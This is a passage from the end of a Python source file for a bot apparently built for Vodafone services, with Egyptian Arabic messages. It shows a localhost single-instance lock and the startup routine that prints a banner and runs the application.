    return 41000 + (int(digest[:4], 16) % 20000)


def acquire_instance_lock() -> bool:
    """يحجز قفلاً محلياً؛ يرجّع False لو نسخة تانية من نفس البوت شغالة."""
    global _INSTANCE_LOCK_SOCKET
    if _INSTANCE_LOCK_SOCKET is not None:
        return True
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    try:
        sock.bind(("127.0.0.1", _instance_lock_port()))
        sock.listen(1)
    except OSError:
        sock.close()
        return False
    _INSTANCE_LOCK_SOCKET = sock
    return True


def release_instance_lock() -> None:
    global _INSTANCE_LOCK_SOCKET
    if _INSTANCE_LOCK_SOCKET is not None:
        try:
            _INSTANCE_LOCK_SOCKET.close()
        except OSError:
            pass
        _INSTANCE_LOCK_SOCKET = None


def main() -> None:
    banner = (
        "\n"
        "╔══════════════════════════════════════════════╗\n"
        "║   ⚡ ULTIMATE VODAFONE BOT — v7.2.0 ⚡        ║\n"
        "║   البوت الشامل لخدمات فودافون                 ║\n"
        "╚══════════════════════════════════════════════╝\n"
        f"  👑 المالك : {OWNER_ID}\n"
        f"  🗄️ القاعدة : {DB_PATH}\n"
        f"  📝 اللوج   : {LOG_FILE}\n"
        "──────────────────────────────────────────────\n"
    )
    print(banner)
    logger.info(banner)

    if not acquire_instance_lock():
        msg = (
            "❌ فيه نسخة تانية من البوت شغالة بالفعل.\n"
            "اقفل النسخة التانية الأول، وبعدين شغّل البوت مرة واحدة بس."
        )
        print(msg)
        logger.error(msg)
        return

    app = build_application()
    try:
        asyncio.run(_run_application(app))
    except KeyboardInterrupt:
        logger.info("👋 تم الإيقاف بواسطة المستخدم")
    except Exception as exc:  # noqa: BLE001
        logger.exception(f"Fatal error: {exc}")
        raise
    finally:
        release_instance_lock()


if __name__ == "__main__":
    main()
